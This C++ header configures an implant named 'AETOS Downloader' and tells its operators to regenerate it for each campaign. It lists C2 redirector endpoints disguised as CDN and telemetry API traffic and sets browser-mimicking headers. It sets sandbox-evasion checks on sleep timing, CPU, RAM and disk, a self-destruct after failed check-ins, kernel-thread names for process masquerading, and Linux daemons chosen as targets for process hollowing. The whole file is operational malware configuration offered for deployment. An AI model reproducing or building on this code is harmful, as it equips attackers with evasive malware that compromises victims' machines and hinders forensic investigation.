/*
 * AETOS Downloader — Configuration Header
 * ─────────────────────────────────────────
 * Hardcoded operational parameters. These values are baked into the binary
 * at compile time. Modify before each deployment.
 *
 * OPSEC: This file should be regenerated per-campaign. Never reuse
 * redirector addresses or crypto parameters across operations.
 */

#ifndef AETOS_CONFIG_H
#define AETOS_CONFIG_H

#include <cstdint>
#include <string>
#include <vector>
#include <array>

namespace aetos {
namespace config {

// ─── Redirector Infrastructure ─────────────────────────────────────────────────
// Disposable VPS endpoints. Agent rotates through these on connection failure.
// Format: "host:port" — all must serve valid TLS on the specified port.
// Replace these with your actual redirector IPs/domains before compilation.

inline const std::vector<std::string> REDIRECTORS = {
    "cdn-assets-01.example.com:443",
    "static-media-02.example.net:443",
    "api-gateway-03.example.org:8443",
    // Add more redirectors for resilience
};

// ─── Communication Parameters ──────────────────────────────────────────────────

// API endpoint paths (must match C2 server route configuration)
constexpr const char* ENDPOINT_REGISTER   = "/api/v2/telemetry/register";
constexpr const char* ENDPOINT_HANDSHAKE  = "/api/v2/telemetry/handshake";
constexpr const char* ENDPOINT_PAYLOAD    = "/api/v2/telemetry/data";
constexpr const char* ENDPOINT_CHECKIN    = "/api/v2/telemetry/checkin";

// User-Agent strings for rotation (must match common browser signatures)
inline const std::vector<std::string> USER_AGENTS = {
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:122.0) Gecko/20100101 Firefox/122.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Safari/605.1.15",
};

// HTTP headers to include for traffic blending
inline const std::vector<std::pair<std::string, std::string>> EXTRA_HEADERS = {
    {"Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"},
    {"Accept-Language", "en-US,en;q=0.9"},
    {"Accept-Encoding", "gzip, deflate, br"},
    {"Sec-Fetch-Dest", "document"},
    {"Sec-Fetch-Mode", "navigate"},
    {"Sec-Fetch-Site", "none"},
    {"Sec-Fetch-User", "?1"},
    {"Upgrade-Insecure-Requests", "1"},
    {"Cache-Control", "max-age=0"},
};

// ─── Timing Parameters ────────────────────────────────────────────────────────

// Base delay between connection attempts (seconds)
constexpr double RETRY_DELAY_BASE     = 5.0;
// Maximum jitter added to retry delay (seconds)
constexpr double RETRY_DELAY_JITTER   = 10.0;
// Maximum number of connection attempts per redirector
constexpr int    MAX_RETRIES_PER_HOST = 3;
// Total connection timeout (seconds)
constexpr long   CONNECT_TIMEOUT      = 15L;
// Operation/transfer timeout (seconds)
constexpr long   TRANSFER_TIMEOUT     = 120L;

// ─── Dead Man's Switch ─────────────────────────────────────────────────────────
// If the downloader cannot reach ANY redirector after this many total attempts,
// it self-destructs to avoid forensic exposure.
constexpr int    DEAD_MAN_MAX_TOTAL_FAILURES = 15;

// ─── Evasion Thresholds ────────────────────────────────────────────────────────

// Minimum elapsed time for a sleep(2) call to be considered valid (microseconds).
// Sandboxes often fast-forward sleep; if actual elapsed < this, we're sandboxed.
constexpr int64_t SLEEP_CHECK_THRESHOLD_US = 1800000;  // 1.8 seconds (for 2s sleep)

// Minimum number of CPU cores to proceed (most analysis VMs have 1-2)
constexpr int     MIN_CPU_CORES            = 2;

// Minimum RAM in MB to proceed (most sandboxes allocate small amounts)
constexpr int64_t MIN_RAM_MB               = 2048;

// Minimum disk size in GB to proceed
constexpr int64_t MIN_DISK_GB              = 40;

// ─── Crypto Parameters ────────────────────────────────────────────────────────

// DH parameter size in bits (2048 is the minimum for security)
constexpr int     DH_PARAM_BITS            = 2048;

// AES-256-GCM IV size in bytes
constexpr int     AES_GCM_IV_SIZE          = 12;
// AES-256-GCM tag size in bytes
constexpr int     AES_GCM_TAG_SIZE         = 16;
// AES-256 key size in bytes
constexpr int     AES_KEY_SIZE             = 32;

// HKDF info string for session key derivation
constexpr const char* HKDF_INFO            = "aetos-session-v1";
// HKDF salt (should be randomized per campaign)
constexpr const char* HKDF_SALT            = "f7a91c3e2b8d054a";

// ─── Process Masquerade ────────────────────────────────────────────────────────

// Process names to masquerade as when injecting payload
inline const std::vector<std::string> MASQUERADE_NAMES = {
    "[kworker/0:1-events]",
    "[migration/2]",
    "[ksoftirqd/0]",
    "[rcu_preempt]",
    "[kdevtmpfs]",
    "[bioset]",
};

// Legitimate processes to consider for process hollowing
inline const std::vector<std::string> HOLLOW_TARGETS = {
    "/usr/sbin/atd",
    "/usr/sbin/cron",
    "/usr/lib/systemd/systemd-logind",
    "/usr/sbin/irqbalance",
    "/usr/sbin/rsyslogd",
};

// ─── Agent Identification ──────────────────────────────────────────────────────

// Pre-shared key used for initial registration HMAC
// MUST match the C2 server's configured PSK
constexpr const char* AGENT_PSK = "CHANGEME-GENERATE-RANDOM-64CHAR-HEX-STRING-PER-CAMPAIGN-HERE!!";

// Campaign identifier (helps C2 group agents by operation)
constexpr const char* CAMPAIGN_ID = "AETOS-OP-001";

}  // namespace config
}  // namespace aetos

#endif  // AETOS_CONFIG_H
